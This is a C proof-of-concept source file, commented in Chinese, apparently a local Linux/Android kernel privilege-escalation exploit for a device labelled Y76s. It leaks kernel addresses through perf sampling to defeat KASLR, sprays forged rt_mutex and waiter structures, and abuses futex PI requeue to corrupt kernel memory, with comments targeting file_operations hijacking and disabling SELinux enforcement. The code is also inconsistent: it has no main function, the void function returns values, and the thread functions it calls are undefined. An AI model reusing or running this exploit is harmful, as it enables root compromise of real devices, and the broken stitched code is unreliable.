/* y76_poc.c — Y76s 端到端 PoC
 * 流程：KernelSnitch(0x380) → base=mm&~0x7fff → skb 喷溅 payload
 *      → EDEADLK → waiter 用 pselect 写 W 的 6 个字段 → sched_setattr 触发
 * 判据：链干净返回 ⇒ 设备不崩；payload 未落地 / 映射错 ⇒ 崩
 * 布局（Y76s）：W = bits+0x30 ⇒ W+0 = global word 6, W+0x38 = word 13
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/select.h>
#include <sys/resource.h>
#include <sys/time.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/wait.h>
#include <dirent.h>
#include <netinet/in.h>
#include <linux/futex.h>
#include <time.h>
#include "kernelsnitch/kernelsnitch.h"

#define NFDS        320
#define LOCK_OFF    0xef0
#define W0_OFF      0x2220
#define SKB_SEND    (32*1024*2)

static volatile uint32_t *f_target,*f_wait,*f_chain;

/* ===== perf 采样：算 waiter 线程的 stack_base，进而得到 W ===== */
#include <linux/perf_event.h>

/* ===== ipv6 greqs 载体（参考 4.14-GhostLock-Root 的 G3 stamp） =====
 * setsockopt(AF_INET6, IPPROTO_IPV6, 46=MCAST_JOIN_SOURCE_GROUP, buf, 264)
 * do_ipv6_setsockopt 把 264 字节拷到自己的栈帧 SP+0x30
 *   greqs = E - 0x270,  W = E - 0x1E0 = greqs + 0x90
 * 我们只关心"拷贝落点"，用 family=0 让它返回 -EADDRNOTAVAIL
 */
static int g_greqs_sock = -1;

static int greqs_setup(void) {
  g_greqs_sock = socket(AF_INET6, SOCK_DGRAM, 0);
  return g_greqs_sock;
}

/* 把 264 字节 payload 塞进 group_source_req 并通过 setsockopt 落到内核栈 */
static int greqs_stamp(const unsigned char *stamp264) {
  if (g_greqs_sock < 0) return -1;
  errno = 0;
  int rc = setsockopt(g_greqs_sock, IPPROTO_IPV6, 46 /* MCAST_JOIN_SOURCE_GROUP */,
                      stamp264, (socklen_t)264);
  /* 期望返回 -1 且 errno == EADDRNOTAVAIL */
  return (rc == 0) ? 0 : -errno;
}

#define HW_PAGES 64   /* perf ring 数据区页数（256KB） */
static uint64_t g_ips[512]; static int g_nips = 0;
static uint64_t g_slide = 0;    /* 提前算出的 KASLR slide */
static uint64_t g_dwin = 0;   /* D: fake_lock + dummy */
static uint64_t g_misclist = 0; /* &misc_list（含 slide）*/
static uint64_t g_cwin = 0;   /* C: fake_lock + dummy */
static uint64_t g_bwin = 0;   /* B: 假 fops 表 */
static uint64_t g_pbase = 0;    /* 受控页基址（mm & ~0x1FFF）*/
static uint64_t g_ashslot = 0;  /* ashmem miscdevice.fops 的地址（含 slide）*/
static uint64_t g_sel = 0;
static uint64_t g_child = 0;   /* .bss 地址：byte1=0 ⇒ enforcing=0；[+0x10]=0 ⇒ rb_next 不乱走 */   /* ★ selinux_state.enforcing 运行时地址 */
static uint32_t g_minor = 0;       /* 伪造的 minor 号 */
static int g_perf_fd = -1;
static void *g_perf_ring = MAP_FAILED;
static volatile struct perf_event_mmap_page *g_perf_mp;
static unsigned char *g_perf_base;
static uint64_t g_perf_mask;
static uint64_t g_perf_tail;

static int perf_setup(int tid) {
  struct perf_event_attr a;
  int pgsz;
  memset(&a, 0, sizeof a);
  a.size = sizeof a;
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 10000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;
  g_perf_fd = (int)syscall(__NR_perf_event_open, &a, (pid_t)tid, -1, -1, 0);
  if (g_perf_fd < 0) return -1;
  pgsz = (int)sysconf(_SC_PAGESIZE);
  g_perf_ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
  if (g_perf_ring == MAP_FAILED) return -1;
  g_perf_mp = (volatile struct perf_event_mmap_page *)g_perf_ring;
  g_perf_base = (unsigned char *)g_perf_ring + pgsz;
  g_perf_mask = (uint64_t)(HW_PAGES*pgsz - 1);
  g_perf_tail = 0;
  return 0;
}

/* 从 ring 里找 waiter_tid 的内核样本，返回 stack_base；失败返回 0 */
static uint64_t perf_stack_base(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? (found_sp & ~0x3FFFULL) : 0;
}

static uint64_t g_W = 0;   /* perf 测出的 rt_mutex_waiter 绝对地址 */
static int g_bitshift = 0;   /* 补偿 bits 与 W-0x30 的偏差（word 计） */
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, owner_tid, forged, armed, waiter_sampled;
static int g_timeout_ms = 15000;
static int g_delay_us  = 0;
static uint64_t base, fake_lock, fake_w0;
static int sv[2];

static void perf_close(void) {
  if (g_perf_ring && g_perf_ring != MAP_FAILED) { munmap(g_perf_ring, (size_t)(1+HW_PAGES)*4096); g_perf_ring = MAP_FAILED; }
  if (g_perf_fd >= 0) { close(g_perf_fd); g_perf_fd = -1; }
  g_perf_mp = NULL; g_perf_base = NULL; g_nips = 0;
}

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void put_gword(fd_set *in, fd_set *out, fd_set *ex, int w, uint64_t value){
  int base_bit = w*64, set = base_bit/NFDS, bit = base_bit%NFDS;
  for (int i=0;i<64;i++){
    if (!((value>>i)&1ULL)) continue;
    int b=bit+i; if (b>=NFDS) break;
    if (set==0) FD_SET(b,in); else if (set==1) FD_SET(b,out); else FD_SET(b,ex);
  }
}
#ifndef MMSZ
#define MMSZ 0x380
#endif
static int g_word = 9;
static int g_lo = 0, g_hi = 14;
static int g_pipe[2] = {-1,-1};

/* ===== 受控页：8KB 载荷 + 1024 socketpair 原地回收 ===== */
#define KRW_PAGE      8192
#define KRW_DUMMY     0x000
#define KRW_FOPS      0x200
#define KRW_LOCK      0x400
#define KRW_NSOCK     1024

static uint8_t g_krw_payload[KRW_PAGE];
static int g_krw_sv[KRW_NSOCK][2];
static int g_krw_nsock = 0;


static uint64_t perf_compute_slide(void);

/* 提前求 slide：主线程自己挂 perf，跑一段 syscall 产生样本，再走已有的 IP 匹配 */
static uint64_t slide_quick(void) {
  /* ★ 在 fork 出的子进程里算 slide，主线程完全不碰 perf（避免污染 waiter 的环）*/
  int pfd[2];
  if (pipe(pfd) != 0) return 0;
  pid_t c = fork();
  if (c == 0) {
    close(pfd[0]);
    uint64_t sl = 0;
    if (perf_setup((int)syscall(SYS_gettid)) == 0) {
      int fw = 0x1234;
      for (int k = 0; k < 20000; k++) syscall(SYS_futex, &fw, 0, 0x9999, NULL, NULL, 0);
      (void)perf_stack_base((int)syscall(SYS_gettid));
      sl = perf_compute_slide();
    }
    ssize_t wr = write(pfd[1], &sl, sizeof sl); (void)wr;
    _exit(0);
  }
  close(pfd[1]);
  uint64_t sl = 0;
  ssize_t rr = read(pfd[0], &sl, sizeof sl); (void)rr;
  close(pfd[0]);
  int st; waitpid(c, &st, 0);
  return sl;
}

static void krw_build_payload(uint64_t pb) {
  memset(g_krw_payload, 0, sizeof g_krw_payload);
  /* dummy waiter @0x000（作为 rb_leftmost，避免 rb_next 遍历） */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x00) = 1;        /* parent_color: black, no parent */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x08) = 0;        /* rb_right */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x10) = 0;        /* rb_left  */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x30) = 0;        /* task */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x38) = pb + KRW_LOCK;  /* lock */
  *(uint64_t*)(g_krw_payload + KRW_DUMMY + 0x40) = 100;      /* prio（与 W 的 130 不同）*/
  /* fake file_operations @0x200 */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x00) = 0;                       /* owner */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x10) = 0xffffff800851d8acULL + g_slide;  /* read  = configfs_read_file */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x18) = 0xffffff800851da94ULL + g_slide;  /* write = configfs_write_file */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x48) = 0;   /* unlocked_ioctl = 0（不调用）*/
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x58) = 0;   /* mmap = 0 */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x60) = 0;   /* open（候选槽 A）= 0 */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x68) = 0;   /* open（候选槽 B）= 0 */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x70) = 0;   /* release（候选 A）= 0 */
  *(uint64_t*)(g_krw_payload + KRW_FOPS + 0x78) = 0;   /* release（候选 B）= 0 */
  /* fake rt_mutex @0x400 */
  *(uint64_t*)(g_krw_payload + KRW_LOCK + 0x00) = 0;                 /* wait_lock */
  *(uint64_t*)(g_krw_payload + KRW_LOCK + 0x08) = pb + KRW_DUMMY;    /* waiters.rb_node = dummy（让树自洽）*/
  *(uint64_t*)(g_krw_payload + KRW_LOCK + 0x10) = pb + KRW_DUMMY;    /* rb_leftmost */
  *(uint64_t*)(g_krw_payload + KRW_LOCK + 0x18) = 0;                 /* owner */
}

static int krw_sockets_all(void) {
  int buf = 1 << 20;
  for (g_krw_nsock = 0; g_krw_nsock < KRW_NSOCK; g_krw_nsock++) {
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, g_krw_sv[g_krw_nsock]) != 0) break;
    setsockopt(g_krw_sv[g_krw_nsock][0], SOL_SOCKET, SO_SNDBUF, &buf, sizeof buf);
    setsockopt(g_krw_sv[g_krw_nsock][1], SOL_SOCKET, SO_RCVBUF, &buf, sizeof buf);
  }
  return g_krw_nsock;
}

static int krw_spray(void) {
  int sent = 0;
  for (int i = 0; i < g_krw_nsock; i++)
    if (send(g_krw_sv[i][0], g_krw_payload, KRW_PAGE, MSG_DONTWAIT) == KRW_PAGE) sent++;
  return sent;
}


/* ===== 暂存线程：测栈底 → 算窗口 → pselect 写 payload → 阻塞 ===== */
static pthread_mutex_t g_perf_mtx = PTHREAD_MUTEX_INITIALIZER;
struct sc_arg { volatile uint64_t win; volatile int ready; int which;
                volatile int tid; volatile int cmd; };  /* cmd: 0=idle 1=futex loop 2=park */
static struct sc_arg g_scD = {0,0,0,0,0}, g_scB = {0,0,1,0,0}, g_scC = {0,0,2,0,0};

/* 与 pselect_forge 帧形状相同的阻塞函数（局部变量集合一致）*/
static void park_payload(const uint64_t w[15]) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb = 0;      /* 与 pselect_forge 同名同类型的局部变量，保证帧布局一致 */
  uint64_t T  = 0;
  uint64_t R  = 0;
  uint64_t PC = 0;
  (void)cb; (void)T; (void)R; (void)PC;
  for (int i = 0; i < 15; i++) if (w[i]) put_gword(&in,&out,&ex, i, w[i]);
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in) || FD_ISSET(fd,&out) || FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  syscall(SYS_pselect6, NFDS, &in,&out,&ex, NULL, NULL);
}

static void *scratch_fn(void *arg) {
  struct sc_arg *a = (struct sc_arg *)arg;
  a->tid = (int)syscall(SYS_gettid);
  a->ready = 1;
  /* 等 main 让本线程产生样本（cmd=1）*/
  while (a->cmd != 1) usleep(1000);
  { int fw = 0x1234;
    for (int k = 0; k < 30000; k++) syscall(SYS_futex, &fw, 0, 0x9999, NULL, NULL, 0); }
  a->cmd = 3;                       /* 样本已产生 */
  /* 等 main 测完并算好窗口地址（cmd=2）*/
  while (a->cmd != 2) usleep(1000);
  {
    uint64_t w[15]; memset(w, 0, sizeof w);
    if (a->which == 0) {
      w[1]  = a->win + 0x20;    /* rb_node     = dummy */
      w[2]  = a->win + 0x20;    /* rb_leftmost = dummy */
      w[4]  = 1;                /* dummy.parent_color */
      w[11] = a->win + 0x00;    /* dummy.lock = fake_lock */
    } else if (a->which == 1) {
      w[2]  = 0xffffff800851d8acULL + g_slide;
      w[3]  = 0xffffff800851da94ULL + g_slide;
      w[9]  = 0xffffff8008fb4d50ULL + g_slide;
      w[12] = 0xffffff8008fb55e8ULL + g_slide;
    } else {
      w[0]  = 127;              /* minor */
      w[2]  = g_bwin;           /* fops  */
      w[3]  = g_misclist;       /* list.next */
    }
    park_payload(w);
  }
  return NULL;
}

static void pselect_forge(void){
  uint64_t w[15]; memset(w, 0, sizeof w);
  printf("KRWFORGE misc_list=%#llx C=%#llx B=%#llx D=%#llx\n",
         (unsigned long long)g_misclist, (unsigned long long)g_cwin,
         (unsigned long long)g_bwin, (unsigned long long)g_dwin);
  fflush(stdout);
  { const char *no3 = getenv("KS_NO3T");
    if (no3) {
      g_misclist = 0xffffff800a57a558ULL + g_slide;
      printf("NO3T mode: single-window layout, misc_list=%#llx\n",
             (unsigned long long)g_misclist); fflush(stdout);
    } else {
      pthread_t tb, tc2, td;
      pthread_create(&tb,  NULL, scratch_fn, &g_scB);
      pthread_create(&tc2, NULL, scratch_fn, &g_scC);
      pthread_create(&td,  NULL, scratch_fn, &g_scD);
      g_misclist = 0xffffff800a57a558ULL + g_slide;
      struct sc_arg *arr[3] = { &g_scB, &g_scC, &g_scD };
      for (int i = 0; i < 3; i++) {
        int w = 0;
        while (!arr[i]->ready && w < 8000) { usleep(1000); w++; }
        int tid = arr[i]->tid;
        uint64_t base = 0;
        for (int attempt = 0; attempt < 4 && base == 0; attempt++) {
          pthread_mutex_lock(&g_perf_mtx);
          if (perf_setup(tid) != 0) { pthread_mutex_unlock(&g_perf_mtx); usleep(5000); continue; }
          arr[i]->cmd = 1;
          { int w2 = 0; while (arr[i]->cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
          usleep(10000);
          uint64_t b = perf_stack_base(tid);
          perf_close();
          pthread_mutex_unlock(&g_perf_mtx);
          if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
        }
        arr[i]->win = base + 0x3CB0;
        printf("SCRATCH %d tid=%d base=%#llx win=%#llx\n", i, tid,
               (unsigned long long)base, (unsigned long long)arr[i]->win);
        fflush(stdout);
      }
      g_bwin = g_scB.win; g_cwin = g_scC.win; g_dwin = g_scD.win;
      printf("SCRATCH B=%#llx C=%#llx D=%#llx misc_list=%#llx\n",
             (unsigned long long)g_bwin,(unsigned long long)g_cwin,
             (unsigned long long)g_dwin,(unsigned long long)g_misclist);
      fflush(stdout);
      for (int i = 0; i < 3; i++) arr[i]->cmd = 2;
    }
  }
  /* ★★★ 三线程设计不需要 mm 泄漏 / fill / kill / socket 回收 ⇒ 直接跳到 arming */
  printf("SKIP-RECLAIM (3-thread design needs no page)\n"); fflush(stdout);
  goto have_page;
have_page:;
  /* ★ 直接基于 KernelSnitch 给出的 mm_struct 地址：
   *   mm+0x00 mmap=0, mm+0x08 mm_rb=0
   *   mm+0x70 = 0                 → fake_lock+0x00 = wait_lock = 0 ✓
   *   mm+0x78 = &mmlist           → fake_lock+0x08 = rb_root ✓
   *   mm+0x80 = &mmlist           → fake_lock+0x10 = rb_leftmost = 合法指针 ✓
   *   mm+0x88 = 0                 → fake_lock+0x18 = owner = 0 ✓
   */
  /* 已在上面的 reclaim 段设置 fake_lock/fake_w0（参考顺序） */
  printf("base=0x%llx lock=0x%llx w0=0x%llx\n",
    (unsigned long long)base,(unsigned long long)fake_lock,(unsigned long long)fake_w0); fflush(stdout);
  /* payload：LOCK 段 + W0 段 */
  static char buf[SKB_SEND];
  for (int off=0; off+W0_OFF+0x80 < SKB_SEND; off+=32768){
    unsigned char *p=(unsigned char*)buf+off;
    *(uint64_t*)(p+LOCK_OFF+0x00)=0;          /* wait_lock */
    *(uint64_t*)(p+LOCK_OFF+0x08)=fake_w0;    /* waiters.rb_node */
    *(uint64_t*)(p+LOCK_OFF+0x10)=fake_w0;    /* rb_leftmost */
    *(uint64_t*)(p+LOCK_OFF+0x18)=0;          /* owner=NULL */
    /* ★ 坑3: 伪造 waiter (w0) 的 prio 写 1000（超级不优），
     *   保证我们的 W(prio=120) 永远是 top waiter → 触发 [11] 分支 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* w0.__rb_parent_color = 1 (black, no parent) */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x30)=0;            /* w0.task = NULL */
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* w0.lock = fake_lock */
    *(uint64_t*)(p+W0_OFF+0x40)=1000;         /* ★★ w0.prio = 1000 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* fake_waiter 黑节点 */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* fake_waiter->lock */
  }
  /* ★ 旧的 2000 次 DGRAM 喷溅已删除：它会在正确的 reclaim 之后
   *   用旧 buf 的内容重新覆盖我们刚回收的页。 */
  printf("sprayed=0 (old spray disabled, using reference reclaim)\n"); fflush(stdout);
  /* EDEADLK */
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  /* ★ 必须等 owner_thread 真正阻塞在 f_chain 上，否则 requeue 成不了环 */
  { int k; char wcbuf[128];
    for (k = 0; k < 3000; k++) {
      char pp[128]; wcbuf[0] = 0;
      snprintf(pp, sizeof pp, "/proc/self/task/%d/wchan", owner_tid);
      FILE *f = fopen(pp, "r");
      if (f) { if (fgets(wcbuf, sizeof wcbuf, f)) { char *nl=strchr(wcbuf,'\n'); if(nl)*nl=0; } fclose(f); }
      if (wcbuf[0] && strcmp(wcbuf, "0") != 0) break;
      usleep(1000);
    }
    printf("OWNER_WCHAN=%s (waited %d ms)\n", wcbuf, k);
    fflush(stdout);
    usleep(50000);   /* ★ 让 A 稳定停在 f_chain 的 rt_mutex 等待上 */
  }
  { int w = 0; while (!waiter_sampled && w < 20000) { usleep(1000); w++; } }
  {   /* ★ perf 采样得到 stack_base → W = stack_base + 0x3CE0 */
      uint64_t sb = perf_stack_base(waiter_tid);
      if (sb) {
        g_W = sb + 0x3CE0ULL;
        printf("PERF stack_base=%#llx  W=%#llx\n",
               (unsigned long long)sb, (unsigned long long)g_W);
        { uint64_t sl = perf_compute_slide();
          g_sel = 0xffffff8009d02af8ULL + sl;
          g_child = 0xffffff800a6f0000ULL + sl;
          {
            const char *tt = getenv("KS_TGT");
            uint64_t tbase = tt ? strtoull(tt, 0, 0) : 0xffffff800a4b3480ULL;
            g_ashslot = tbase + (g_slide ? g_slide : sl);
          }   /* /dev/uinput 的 miscdevice.fops */   /* ★ &selinux_state（写指针：disabled=1）*/
          g_minor = 255;
          printf("PERF misc_list=%#llx minor=%u\n",
                 (unsigned long long)g_sel, g_minor);
          fflush(stdout);
        }
      } else {
        printf("PERF failed to sample waiter_tid=%d -- aborting (g_W=0)\n", waiter_tid);
        fflush(stdout);
        return 1;          /* ★ g_W==0 时绝不能触发链：word13 会写成 -0x30 */
      }
      fflush(stdout);
  }
  usleep(100000);
  {   /* ★ 验证每个线程的 wchan（阻塞在哪个内核函数） */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de;
      int shown = 0;
      while (d && (de = readdir(d)) && shown < 8) {
        if (de->d_name[0] == '.') continue;
        char pg[128]; char wc[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/wchan", de->d_name);
        FILE *wf = fopen(pg, "r");
        if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
        char st[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/stat", de->d_name);
        FILE *sf = fopen(pg, "r");
        if (sf) { if (fgets(st, sizeof st, sf)) { char *p2 = strrchr(st, ')'); if (p2 && p2[1]==' ') memmove(st, p2+2, strlen(p2+2)+1); } fclose(sf); }
        printf("TID %s state=[%.2s] wchan=%s\n", de->d_name, st, wc); fflush(stdout);
        shown++;
      }
      if (d) closedir(d);
  }
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!armed && w<30000){ usleep(1000); w++; } }
  usleep(200000);   /* 给 pselect 200ms 进入内核并完成拷贝 */
  printf("forged=%d armed=%d\n",forged,armed); fflush(stdout);
  {   /* ★ 验证 waiter 线程现在阻塞在 pselect6（进内核了） */
      char pg[128]; char wc[128] = "-";
      snprintf(pg, sizeof pg, "/proc/self/task/%d/wchan", waiter_tid);
      FILE *wf = fopen(pg, "r");
      if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
      printf("WAITER_WCHAN=%s\n", wc); fflush(stdout);
  }
  usleep(200000);   /* 确保 pselect 已进入内核并完成拷贝 */
  struct sched_attr_k at;
  for(int i=0;i<8;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice=(i%2)?-5:5; errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);
    /* ★ 每次之后立刻打一行：能区分「链挂死」与「链返回」*/
    if (i == 0 || i == 7) { printf("AFTER-SETATTR[%d] alive\n", i); fflush(stdout); }
  }
  { /* ★ 验证 fops 劫持：open("/dev/uinput") 后若能改 ashmem 名字，说明 f_op 已是我们表 */
    int afd = open("/dev/ion", O_RDWR);
    printf("ION fd=%d errno=%d\n", afd, errno); fflush(stdout);
    if (afd >= 0) {
      char nm[64]; memset(nm,0,sizeof nm);
      errno=0; long r1 = ioctl(afd, 0x41007701 /*ASHMEM_SET_NAME*/, "GLTEST123");
      printf("SET_NAME r=%ld errno=%d\n", r1, errno); fflush(stdout);
      errno=0; long r2 = ioctl(afd, 0x81007702 /*ASHMEM_GET_NAME*/, nm);
      printf("GET_NAME r=%ld errno=%d name='%s'\n", r2, errno, nm); fflush(stdout);
      close(afd);
    }
  }
  printf("SURVIVED\n"); fflush(stdout);
  sleep(2);
  return 0;
}
